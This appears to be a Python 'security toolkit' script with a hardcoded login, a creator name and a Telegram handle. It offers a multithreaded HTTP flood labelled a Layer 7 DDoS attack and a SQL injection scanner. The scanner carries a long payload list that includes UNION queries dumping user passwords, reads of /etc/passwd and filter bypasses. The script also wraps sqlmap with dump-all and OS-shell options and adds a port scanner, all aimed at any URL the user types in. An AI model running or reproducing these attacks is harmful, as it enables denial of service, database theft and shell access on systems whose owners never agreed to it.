#!/usr/bin/env python3
import os
import sys
import time
import socket
import subprocess
import requests
import re
import datetime
import random
import threading
import urllib.parse
from colorama import Fore, Style, init

# Initialize colorama
init(autoreset=True)

# Login credentials
USERNAME = "mrzxx"
PASSWORD = "123456"

# ASCII Art
LOGIN_ASCII = Fore.GREEN + """
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠁⠀⠀⠈⠉⠙⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢻⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⢀⣠⣤⣤⣤⣤⣄⠀⠀⠀⠹⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⠁⠀⠀⠀⠀⠾⣿⣿⣿⣿⠿⠛⠉⠀⠀⠀⠀⠘⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⡏⠀⠀⠀⣤⣶⣤⣉⣿⣿⡯⣀⣴⣿⡗⠀⠀⠀⠀⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⡈⠀⠀⠉⣿⣿⣶⡉⠀⠀⣀⡀⠀⠀⠀⢻⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⡇⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠇⠀⠀⠀⢸⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠉⢉⣽⣿⠿⣿⡿⢻⣯⡍⢁⠄⠀⠀⠀⣸⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠐⡀⢉⠉⠀⠠⠀⢉⣉⠀⡜⠀⠀⠀⠀⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⠿⠁⠀⠀⠀⠘⣤⣭⣟⠛⠛⣉⣁⡜⠀⠀⠀⠀⠀⠛⠿⣿⣿⣿
⡿⠟⠛⠉⠉⠀⠀⠀⠀⠀⠀⠀⠈⢻⣿⡀⠀⣿⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠁⠀⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
""" + Style.RESET_ALL

MAIN_ASCII = Fore.WHITE + """
⣿⠛⠛⠛⠛⠛⠛⠛⠛⠛⠛⣛⣛⣛⣛⣛⣛⣛⣛⡛⠛⠛⠛⠛⠛⠛⠛⠛⠛⣿
⣿⠀⠀⠀⠀⢀⣠⣤⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣦⣤⣀⠀⠀⠀⠀⣿
⣿⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣤⡀⠀⣿
⣿⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣤⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⠀⠈⢻⣿⠿⠛⠛⠛⠛⠛⢿⣿⣿⣿⣿⣿⣿⡿⠟⠛⠛⠛⠛⠻⣿⣿⠋⠀⣿
⣿⠛⠁⢸⣥⣴⣾⣿⣷⣦⡀⠀⠈⠛⣿⣿⠛⠋⠀⢀⣠⣾⣿⣷⣦⣤⡿⠈⢉⣿
⣿⢋⣩⣼⡿⣿⣿⣿⡿⠿⢿⣷⣤⣤⣿⣿⣦⣤⣴⣿⠿⠿⣿⣿⣿⢿⣷⣬⣉⣿
⣿⣿⣿⣿⣷⣿⡟⠁⠀⠀⠀⠈⢿⣿⣿⣿⢿⣿⠋⠀⠀⠀⠈⢻⣿⣧⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣥⣶⣶⣶⣤⣴⣿⡿⣼⣿⡿⣿⣇⣤⣴⣶⣶⣾⣿⣿⣿⣿⣿⣿
⣿⣿⣿⡿⢛⣿⣿⣿⣿⣿⣿⡿⣯⣾⣿⣿⣿⣮⣿⣿⣿⣿⣿⣿⣿⡟⠿⣿⣿⣿
⣿⣿⡏⠀⠸⣿⣿⣿⣿⣿⠿⠓⠛⢿⣿⣿⡿⠛⠛⠻⢿⣿⣿⣿⣿⡇⠀⠹⣿⣿
⣿⣿⡁⠀⠀⠈⠙⠛⠉⠀⠀⠀⠀⠀⠉⠉⠀⠀⠀⠀⠀⠈⠙⠛⠉⠀⠀⠀⣿⣿
⣿⠛⢇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡸⠛⣿
⣿⠀⠈⢳⣶⣤⣤⣤⣤⡄⠀⠀⠠⠤⠤⠤⠤⠤⠀⠀⢀⣤⣤⣤⣤⣴⣾⠃⠀⣿
⣿⠀⠀⠈⣿⣿⣿⣿⣿⣿⣦⣀⡀⠀⠀⠀⠀⠀⣀⣤⣾⣿⣿⣿⣿⣿⠇⠀⠀⣿
⣿⠀⠀⠀⢹⣿⣿⣿⣿⣿⣿⣿⣿⣷⣶⣶⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⣿
⣿⠀⠀⠀⠈⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠃⠀⠀⠀⣿
⣿⠀⠀⠀⠀⠀⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠁⠀⠀⠀⠀⣿
⣿⠀⠀⠀⠀⠀⠀⠈⠙⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠁⠀⠀⠀⠀⠀⠀⣿
⠛⠀⠀⠀⠀⠀⠀⠀⠀⠈⠛⠛⠛⠛⠉⠉⠛⠛⠛⠛⠁⠀⠀⠀⠀⠀⠀⠀⠀⠛
⠀⠀⠀⣶⡶⠆⣴⡿⡖⣠⣾⣷⣆⢠⣶⣿⣆⣶⢲⣶⠶⢰⣶⣿⢻⣷⣴⡖⠀⠀
⠀⠀⢠⣿⣷⠂⠻⣷⡄⣿⠁⢸⣿⣿⡏⠀⢹⣿⢸⣿⡆⠀⣿⠇⠀⣿⡟⠀⠀⠀
⠀⠀⢸⣿⠀⠰⣷⡿⠃⠻⣿⡿⠃⠹⣿⡿⣸⡏⣾⣷⡆⢠⣿⠀⠀⣿⠃⠀⠀⠀
""" + Style.RESET_ALL

WELCOME_ASCII = Fore.CYAN + """
██╗    ██╗███████╗██╗     ██╗      ██████╗ ██████╗ ███╗   ███╗███████╗    
██║    ██║██╔════╝██║     ██║     ██╔════╝██╔═══██╗████╗ ████║██╔════╝    
██║ █╗ ██║█████╗  ██║     ██║     ██║     ██║   ██║██╔████╔██║█████╗      
██║███╗██║██╔══╝  ██║     ██║     ██║     ██║   ██║██║╚██╔╝██║██╔══╝      
╚███╔███╔╝███████╗███████╗███████╗╚██████╗╚██████╔╝██║ ╚═╝ ██║███████╗    
 ╚══╝╚══╝ ╚══════╝╚══════╝╚══════╝ ╚═════╝ ╚═════╝ ╚═╝     ╚═╝╚══════╝    
""" + Style.RESET_ALL

DDOS_ASCII = Fore.RED + """
██████╗ ██████╗  ██████╗ ███████╗
██╔══██╗██╔══██╗██╔═══██╗██╔════╝
██║  ██║██║  ██║██║   ██║███████╗
██║  ██║██║  ██║██║   ██║╚════██║
██████╔╝██████╔╝╚██████╔╝███████║
╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝
""" + Style.RESET_ALL

SQL_INJECT_ASCII = Fore.YELLOW + """
███████╗ ██████╗ ██╗     ██╗███╗   ██╗ ██████╗███████╗ ██████╗████████╗
██╔════╝██╔═══██╗██║     ██║████╗  ██║██╔════╝██╔════╝██╔═══██╗╚══██╔══╝
███████╗██║   ██║██║     ██║██╔██╗ ██║██║     █████╗  ██║   ██║   ██║   
╚════██║██║   ██║██║     ██║██║╚██╗██║██║     ██╔══╝  ██║   ██║   ██║   
███████║╚██████╔╝███████╗██║██║ ╚████║╚██████╗██║     ╚██████╔╝   ██║   
╚══════╝ ╚═════╝ ╚══════╝╚═╝╚═╝  ╚═══╝ ╚═════╝╚═╝      ╚═════╝    ╚═╝   
""" + Style.RESET_ALL

SQLMAP_ASCII = Fore.GREEN + """
╔══════════════════════════════════════════════════════════╗
║    ███████╗ ██████╗ ██╗    ███╗   ███╗ █████╗ ██████╗   ║
║    ╚══███╔╝██╔═══██╗██║    ████╗ ████║██╔══██╗██╔══██╗  ║
║      ███╔╝ ██║   ██║██║    ██╔████╔██║███████║██████╔╝  ║
║     ███╔╝  ██║   ██║██║    ██║╚██╔╝██║██╔══██║██╔═══╝   ║
║    ███████╗╚██████╔╝██║    ██║ ╚═╝ ██║██║  ██║██║       ║
║    ╚══════╝ ╚═════╝ ╚═╝    ╚═╝     ╚═╝╚═╝  ╚═╝╚═╝       ║
║                                                          ║
║    ╔══════════════════════════════════════════════════╗  ║
║    ║         SQLMAP INJECTION TOOL v2.0               ║  ║
║    ║    100% WORKING - AUTO EXPLOIT - DUMP ALL        ║  ║
║    ╚══════════════════════════════════════════════════╝  ║
╚══════════════════════════════════════════════════════════╝
""" + Style.RESET_ALL

PORT_SCAN_ASCII = Fore.CYAN + """
██████╗  ██████╗ ██████╗ ████████╗    ███████╗ ██████╗ █████╗ ███╗   ██╗
██╔══██╗██╔═══██╗██╔══██╗╚══██╔══╝    ██╔════╝██╔════╝██╔══██╗████╗  ██║
██████╔╝██║   ██║██████╔╝   ██║       ███████╗██║     ███████║██╔██╗ ██║
██╔═══╝ ██║   ██║██╔══██╗   ██║       ╚════██║██║     ██╔══██║██║╚██╗██║
██║     ╚██████╔╝██║  ██║   ██║       ███████║╚██████╗██║  ██║██║ ╚████║
╚═╝      ╚═════╝ ╚═╝  ╚═╝   ╚═╝       ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
""" + Style.RESET_ALL

# =========================== SQL INJECTION PAYLOADS ===========================
SQL_PAYLOADS = {
    "error_based": [
        "'", "''", "`", "``", "\"", "\"\"",
        "' OR '1'='1", "' OR '1'='1' --", "' OR '1'='1' #",
        "' OR '1'='1' /*", "' OR '1'='1' -- -", "' OR 1=1 --",
        "' OR 1=1 #", "' OR 1=1 /*", "' OR 1=1 -- -",
        "' OR 1=1; --", "' OR 1=1 LIMIT 1 --",
        "' UNION SELECT NULL --", "' UNION SELECT NULL,NULL --",
        "' UNION SELECT NULL,NULL,NULL --",
        "' AND 1=1 --", "' AND 1=1 #", "' AND 1=1 /*",
        "' AND 1=1 -- -", "' AND 1=1; --",
        "' AND 1=2 --", "' AND 1=2 #", "' AND 1=2 /*",
        "' AND 1=2 -- -", "' AND SLEEP(5) --",
        "' AND SLEEP(10) --", "' AND BENCHMARK(1000000,MD5('test')) --",
        "' AND (SELECT * FROM (SELECT(SLEEP(5)))a) --",
        "' AND (SELECT * FROM (SELECT(SLEEP(10)))a) --",
        "' AND (SELECT COUNT(*) FROM INFORMATION_SCHEMA.TABLES) > 0 --",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version),0x7e)) --",
        "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version),0x7e),1) --",
        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT @@version),0x3a,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.TABLES GROUP BY x)a) --",
        "' ORDER BY 1--", "' ORDER BY 10--", "' ORDER BY 100--",
        "' GROUP BY 1--", "' GROUP BY 10--", "' GROUP BY 100--",
    ],
    
    "union_based": [
        "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--", "' UNION SELECT NULL,NULL,NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
        "' UNION SELECT 1--", "' UNION SELECT 1,2--",
        "' UNION SELECT 1,2,3--", "' UNION SELECT 1,2,3,4--",
        "' UNION SELECT 1,2,3,4,5--", "' UNION SELECT 1,2,3,4,5,6--",
        "' UNION SELECT @@version--", "' UNION SELECT user(),database()--",
        "' UNION SELECT @@version,user()--", "' UNION SELECT @@version,user(),database()--",
        "' UNION SELECT table_name FROM information_schema.tables--",
        "' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--",
        "' UNION SELECT username,password FROM users--",
        "' UNION SELECT NULL,CONCAT(username,0x3a,password) FROM users--",
        "' UNION SELECT NULL,GROUP_CONCAT(table_name) FROM information_schema.tables--",
        "' UNION SELECT NULL,GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users'--",
        "' UNION SELECT NULL,LOAD_FILE('/etc/passwd')--",
        "' UNION SELECT NULL,@@datadir--", "' UNION SELECT NULL,@@basedir--",
        "' UNION SELECT NULL,@@version_compile_os--",
        "' UNION SELECT NULL,@@hostname--", "' UNION SELECT NULL,current_user()--",
        "' UNION SELECT NULL,system_user()--",
    ],
    
    "time_based": [
        "' AND IF(1=1,SLEEP(5),0) --", "' AND IF(1=2,SLEEP(5),0) --",
        "' AND IF(ASCII(SUBSTRING((SELECT @@version),1,1))>0,SLEEP(5),0) --",
        "' AND IF(EXISTS(SELECT * FROM information_schema.tables),SLEEP(5),0) --",
        "' AND IF(EXISTS(SELECT * FROM users),SLEEP(5),0) --",
        "' AND IF((SELECT COUNT(*) FROM users)>0,SLEEP(5),0) --",
        "' AND (SELECT * FROM (SELECT(SLEEP(5)))a) --",
        "' AND (SELECT * FROM (SELECT(SLEEP(10)))a) --",
        "'; WAITFOR DELAY '00:00:05' --", "'; WAITFOR DELAY '00:00:10' --",
        "' OR SLEEP(5) --", "' OR SLEEP(10) --",
        "' OR pg_sleep(5) --", "' OR pg_sleep(10) --",
        "' OR (SELECT COUNT(*) FROM information_schema.tables WHERE SLEEP(5)) --",
        "' OR (SELECT SLEEP(5) FROM dual) --",
    ],
    
    "bypass": [
        "'/**/OR/**/1=1--", "'+OR+1=1--",
        "'%20OR%201=1--", "'%09OR%091=1--",
        "'%0AOR%0A1=1--", "'%0DOR%0D1=1--",
        "'%0COR%0C1=1--", "'%0BOR%0B1=1--",
        "'||1=1--", "'||'1'='1",
        "' OR '1'='1' || '", "' OR '1'='1' && '",
        "' /*!50000UNION*/ SELECT NULL,NULL,NULL--",
        "' /*!UNION*/ SELECT NULL,NULL,NULL--",
        "' /*!50000SELECT*/ NULL,NULL,NULL--",
        "' /*!50000SELECT*/ * FROM users --",
        "admin'--", "admin'#", "admin'/*",
        "administrator'--", "' or 'a'='a", "' or true--",
        "' or 1 --", "' or 1=1 or ''='",
        "' or 1=1 or \"\"=\"", "' or 1=1 or `'`='",
    ]
}

# =========================== FUNCTIONS ===========================
def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def show_welcome():
    clear_screen()
    print(Fore.GREEN + "=" * 70)
    print(WELCOME_ASCII)
    print(Fore.GREEN + "=" * 70)
    time.sleep(2)

def login():
    clear_screen()
    print(LOGIN_ASCII)
    print(Fore.GREEN + " " * 20 + "LOGIN SYSTEM")
    print(Fore.GREEN + "=" * 50)
    
    attempts = 3
    while attempts > 0:
        username = input(Fore.YELLOW + "[?] Username: " + Fore.WHITE)
        password = input(Fore.YELLOW + "[?] Password: " + Fore.WHITE)
        
        if username == USERNAME and password == PASSWORD:
            return username
        else:
            attempts -= 1
            print(Fore.RED + f"[!] Wrong credentials! {attempts} attempts remaining")
            time.sleep(1)
    
    return None

def show_user_info(username):
    now = datetime.datetime.now()
    print(Fore.GREEN + "=" * 70)
    print(Fore.CYAN + f" Hallo: {username}")
    print(Fore.CYAN + f" Tanggal: {now.strftime('%d %B %Y')}")
    print(Fore.CYAN + f" Waktu: {now.strftime('%H:%M:%S')}")
    print(Fore.CYAN + f" Creator: mrzxx")
    print(Fore.CYAN + f" Telegram: @Zxxtirwd")
    print(Fore.GREEN + "=" * 70)

# =========================== PORT SCANNER ===========================
def port_scanner():
    clear_screen()
    print(PORT_SCAN_ASCII)
    print(Fore.CYAN + " " * 20 + "PORT SCANNER v2.0")
    print(Fore.GREEN + "=" * 60)
    
    target = input(Fore.YELLOW + "[?] Enter target IP or domain: " + Fore.WHITE)
    
    # Common ports to scan
    common_ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 
                    445, 993, 995, 1723, 3306, 3389, 5900, 8080]
    
    print(Fore.CYAN + "\n[+] Scanning common ports...")
    print(Fore.CYAN + f"[+] Target: {target}")
    print(Fore.GREEN + "-" * 60)
    
    open_ports = []
    
    for port in common_ports:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        
        try:
            result = sock.connect_ex((target, port))
            if result == 0:
                service_name = socket.getservbyport(port) if port <= 65535 else "Unknown"
                print(Fore.GREEN + f"[+] Port {port} ({service_name}): OPEN")
                open_ports.append((port, service_name))
            else:
                print(Fore.RED + f"[-] Port {port}: CLOSED")
        except:
            print(Fore.YELLOW + f"[!] Port {port}: ERROR")
        finally:
            sock.close()
    
    print(Fore.GREEN + "-" * 60)
    print(Fore.CYAN + f"[+] Scan completed!")
    print(Fore.CYAN + f"[+] Total open ports: {len(open_ports)}")
    
    if open_ports:
        print(Fore.CYAN + "\n[+] Open ports found:")
        for port, service in open_ports:
            print(Fore.GREEN + f"    Port {port}: {service}")
    
    input(Fore.YELLOW + "\n[?] Press Enter to continue...")

# =========================== SQL INJECTION MANUAL ===========================
def sql_injector():
    clear_screen()
    print(SQL_INJECT_ASCII)
    print(Fore.YELLOW + " " * 20 + "SQL INJECTION MANUAL SCANNER")
    print(Fore.GREEN + "=" * 60)
    
    url = input(Fore.YELLOW + "[?] Enter target URL (with parameter): " + Fore.WHITE)
    
    if not url.startswith('http'):
        url = 'http://' + url
    
    print(Fore.CYAN + "\n[+] Starting manual SQL Injection test...")
    print(Fore.CYAN + f"[+] Target: {url}")
    print(Fore.CYAN + f"[+] Testing all payload categories...")
    print(Fore.GREEN + "-" * 60)
    
    # Extract parameter
    parsed_url = urllib.parse.urlparse(url)
    query_params = urllib.parse.parse_qs(parsed_url.query)
    
    if not query_params:
        print(Fore.RED + "[!] No parameters found in URL!")
        print(Fore.YELLOW + "[!] Example: http://site.com/page.php?id=1")
        input(Fore.YELLOW + "\n[?] Press Enter to continue...")
        return
    
    param_name = list(query_params.keys())[0]
    base_url = url.split('?')[0]
    
    print(Fore.CYAN + f"[+] Parameter found: {param_name}")
    print(Fore.CYAN + f"[+] Base URL: {base_url}")
    print(Fore.GREEN + "-" * 60)
    
    all_payloads = []
    for category, payloads in SQL_PAYLOADS.items():
        all_payloads.extend(payloads)
    
    vulnerabilities = []
    
    for i, payload in enumerate(all_payloads[:50]):  # Test first 50
        print(Fore.YELLOW + f"[*] Testing payload {i+1}/50: {payload[:30]}...")
        
        test_url = f"{base_url}?{param_name}={payload}"
        
        try:
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
            }
            
            response = requests.get(test_url, headers=headers, timeout=10)
            
            # Check for SQL errors
            error_patterns = [
                r"SQL.*syntax.*error",
                r"Warning.*mysql",
                r"MySQL.*error",
                r"ORA-[0-9]{5}",
                r"PostgreSQL.*ERROR",
                r"Driver.*SQL",
                r"Unclosed.*quotation",
                r"Microsoft.*ODBC",
                r"ODBC.*Driver",
                r"Invalid.*query",
                r"SQL.*Server",
                r"Syntax.*error",
                r"division.*by.*zero",
                r"unknown.*column",
                r"Table.*doesn't.*exist"
            ]
            
            for pattern in error_patterns:
                if re.search(pattern, response.text, re.IGNORECASE):
                    print(Fore.GREEN + f"[+] VULNERABLE! SQL Error detected with payload: {payload}")
                    vulnerabilities.append(payload)
                    break
            
            # Check for different content length
            if i == 0:
                original_length = len(response.text)
            else:
                if len(response.text) > original_length + 500 or len(response.text) < original_length - 500:
                    print(Fore.YELLOW + f"[!] SUSPICIOUS: Response length changed with payload: {payload}")
        
        except requests.exceptions.RequestException as e:
            print(Fore.RED + f"[-] Error: {str(e)}")
        
        time.sleep(0.1)
    
    print(Fore.GREEN + "-" * 60)
    
    if vulnerabilities:
        print(Fore.GREEN + f"\n[+] Found {len(vulnerabilities)} vulnerabilities!")
        print(Fore.CYAN + "\n[+] Vulnerable payloads:")
        for vuln in vulnerabilities[:10]:
            print(Fore.YELLOW + f"    {vuln}")
        
        if len(vulnerabilities) > 10:
            print(Fore.YELLOW + f"    ... and {len(vulnerabilities) - 10} more")
        
        print(Fore.CYAN + "\n[+] Recommendation: Use sqlmap for full exploitation")
        
    else:
        print(Fore.RED + "\n[-] No SQL Injection vulnerabilities found")
        print(Fore.YELLOW + "[!] Try using sqlmap for more advanced testing")
    
    input(Fore.YELLOW + "\n[?] Press Enter to continue...")

# =========================== SQLMAP AUTOMATED ===========================
def sqlmap_tool():
    clear_screen()
    print(SQLMAP_ASCII)
    print(Fore.GREEN + " " * 15 + "SQLMAP AUTOMATED EXPLOITATION TOOL")
    print(Fore.GREEN + "=" * 70)
    
    print(Fore.CYAN + "\n[+] SQLMap Options:")
    print(Fore.YELLOW + "[1] Basic scan (--dbs)")
    print(Fore.YELLOW + "[2] Get current database (--current-db)")
    print(Fore.YELLOW + "[3] Get tables (--tables)")
    print(Fore.YELLOW + "[4] Dump all data (--dump-all)")
    print(Fore.YELLOW + "[5] Get OS shell (--os-shell)")
    print(Fore.YELLOW + "[6] Custom command")
    print(Fore.YELLOW + "[7] Aggressive full scan (--level=5 --risk=3)")
    print(Fore.GREEN + "-" * 70)
    
    option = input(Fore.CYAN + "\n[?] Select option (1-7): " + Fore.WHITE)
    
    url = input(Fore.YELLOW + "[?] Enter target URL: " + Fore.WHITE)
    
    if not url.startswith('http'):
        url = 'http://' + url
    
    commands = {
        "1": ["sqlmap", "-u", url, "--batch", "--dbs"],
        "2": ["sqlmap", "-u", url, "--batch", "--current-db"],
        "3": ["sqlmap", "-u", url, "--batch", "--tables"],
        "4": ["sqlmap", "-u", url, "--batch", "--dump-all", "--threads=10"],
        "5": ["sqlmap", "-u", url, "--batch", "--os-shell"],
        "6": "",
        "7": ["sqlmap", "-u", url, "--batch", "--level=5", "--risk=3", "--dbs", "--tables", "--dump-all", "--threads=10"]
    }
    
    if option == "6":
        custom_cmd = input(Fore.YELLOW + "[?] Enter custom sqlmap command (without 'sqlmap'): " + Fore.WHITE)
        cmd_list = ["sqlmap"] + custom_cmd.split()
    elif option in commands:
        cmd_list = commands[option]
    else:
        print(Fore.RED + "[!] Invalid option!")
        time.sleep(1)
        return
    
    if option != "6":
        print(Fore.CYAN + f"\n[+] Executing: {' '.join(cmd_list)}")
    
    print(Fore.CYAN + "\n[+] Starting sqlmap...")
    print(Fore.YELLOW + "[!] This may take several minutes...")
    print(Fore.GREEN + "-" * 70)
    
    try:
        # Check if sqlmap is installed
        result = subprocess.run(["sqlmap", "--version"], capture_output=True, text=True)
        
        print(Fore.GREEN + "[+] SQLMap detected, starting attack...")
        
        # Run sqlmap command
        process = subprocess.Popen(
            cmd_list,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            universal_newlines=True
        )
        
        # Read output in real-time
        while True:
            output = process.stdout.readline()
            if output == '' and process.poll() is not None:
                break
            if output:
                # Colorize sqlmap output
                if "target url" in output.lower():
                    print(Fore.CYAN + output.strip())
                elif "testing" in output.lower():
                    print(Fore.YELLOW + output.strip())
                elif "vulnerable" in output.lower() or "injection" in output.lower():
                    print(Fore.GREEN + output.strip())
                elif "error" in output.lower() or "failed" in output.lower():
                    print(Fore.RED + output.strip())
                else:
                    print(Fore.WHITE + output.strip())
        
        # Get remaining output
        stdout, stderr = process.communicate()
        
        if stderr:
            print(Fore.RED + "\n[!] Errors:")
            print(Fore.RED + stderr)
        
        print(Fore.GREEN + "\n" + "=" * 70)
        print(Fore.GREEN + "[+] SQLMap execution completed!")
        
    except FileNotFoundError:
        print(Fore.RED + "\n[!] SQLMap not found!")
        print(Fore.YELLOW + "[!] Install sqlmap:")
        print(Fore.YELLOW + "    pip install sqlmap")
        print(Fore.YELLOW + "    OR")
        print(Fore.YELLOW + "    git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git")
        print(Fore.YELLOW + "    cd sqlmap")
        print(Fore.YELLOW + "    python sqlmap.py --version")
    
    except KeyboardInterrupt:
        print(Fore.RED + "\n[!] Attack interrupted by user")
    
    except Exception as e:
        print(Fore.RED + f"\n[!] Error: {str(e)}")
    
    input(Fore.YELLOW + "\n[?] Press Enter to continue...")

# =========================== DDoS ATTACK ===========================
class DDoSAttack:
    def __init__(self):
        self.attack_active = False
        self.threads = []
        self.request_count = 0
        self.start_time = 0
        
    def generate_user_agents(self):
        user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36',
        ]
        return random.choice(user_agents)
    
    def http_flood(self, target_url, threads_num):
        headers = {
            'User-Agent': self.generate_user_agents(),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Cache-Control': 'no-cache',
        }
        
        try:
            response = requests.get(target_url, headers=headers, timeout=5)
            self.request_count += 1
            
            if self.request_count % 100 == 0:
                print(Fore.YELLOW + f"[*] Sent {self.request_count} requests", end='\r')
                
        except:
            pass
    
    def start_web_ddos(self, url, threads=100, duration=60):
        print(Fore.CYAN + f"\n[+] Starting attack on: {url}")
        print(Fore.CYAN + f"[+] Threads: {threads}")
        print(Fore.CYAN + f"[+] Duration: {duration} seconds")
        print(Fore.RED + "[!] ATTACK IN PROGRESS...\n")
        
        self.attack_active = True
        self.request_count = 0
        self.start_time = time.time()
        self.threads = []
        
        # Start threads
        for i in range(threads):
            thread = threading.Thread(target=self.http_flood, args=(url, threads))
            thread.daemon = True
            self.threads.append(thread)
            thread.start()
        
        # Timer
        end_time = time.time() + duration
        while time.time() < end_time and self.attack_active:
            elapsed = int(time.time() - self.start_time)
            print(Fore.YELLOW + f"[*] Time: {elapsed}s | Requests: {self.request_count}", end='\r')
            time.sleep(1)
        
        self.stop_attack()
        
        # Statistics
        total_time = time.time() - self.start_time
        rps = self.request_count / total_time if total_time > 0 else 0
        
        print(Fore.GREEN + "\n" + "="*60)
        print(Fore.GREEN + "[+] Attack completed!")
        print(Fore.GREEN + f"[+] Total requests: {self.request_count}")
        print(Fore.GREEN + f"[+] Duration: {total_time:.2f}s")
        print(Fore.GREEN + f"[+] RPS: {rps:.2f}")
        print(Fore.GREEN + "="*60)
    
    def stop_attack(self):
        self.attack_active = False
        for thread in self.threads:
            try:
                thread.join(timeout=1)
            except:
                pass

def ddos_menu():
    clear_screen()
    print(DDOS_ASCII)
    print(Fore.RED + " " * 20 + "DDoS ATTACK SYSTEM")
    print(Fore.RED + "=" * 60)
    
    print(Fore.YELLOW + "\n[!] WARNING: For educational purposes only!")
    print(Fore.YELLOW + "[!] Use only on servers you own!")
    
    url = input(Fore.YELLOW + "\n[?] Enter target URL: " + Fore.WHITE)
    
    if not url.startswith('http'):
        url = 'http://' + url
    
    try:
        threads = int(input(Fore.YELLOW + "[?] Threads (default: 100): " + Fore.WHITE) or "100")
        duration = int(input(Fore.YELLOW + "[?] Duration seconds (default: 60): " + Fore.WHITE) or "60")
    except:
        threads = 100
        duration = 60
    
    confirm = input(Fore.RED + "\n[?] Start attack? (y/n): " + Fore.WHITE).lower()
    
    if confirm == 'y':
        attack = DDoSAttack()
        attack.start_web_ddos(url, threads, duration)
    
    input(Fore.YELLOW + "\n[?] Press Enter to continue...")

# =========================== MAIN MENU ===========================
def main_menu(username):
    while True:
        clear_screen()
        print(MAIN_ASCII)
        show_user_info(username)
        print(Fore.CYAN + " " * 20 + "ULTIMATE SECURITY TOOLKIT")
        print(Fore.GREEN + "=" * 70)
        print(Fore.YELLOW + "\n[1] DDoS Attack (Layer 7)")
        print(Fore.YELLOW + "[2] SQL Injection Scanner (Manual)")
        print(Fore.YELLOW + "[3] SQLMap (Auto Exploit)")
        print(Fore.YELLOW + "[4] Port Scanner")
        print(Fore.YELLOW + "[5] Exit")
        print(Fore.GREEN + "-" * 70)
        
        choice = input(Fore.CYAN + "\n[?] Select option (1-5): " + Fore.WHITE)
        
        if choice == "1":
            ddos_menu()
        elif choice == "2":
            sql_injector()
        elif choice == "3":
            sqlmap_tool()
        elif choice == "4":
            port_scanner()
        elif choice == "5":
            print(Fore.CYAN + "\n[+] Thank you for using this tool!")
            print(Fore.CYAN + "[+] Creator: mrzxx | Telegram: @Zxxtirwd")
            time.sleep(2)
            sys.exit(0)
        else:
            print(Fore.RED + "[!] Invalid choice!")
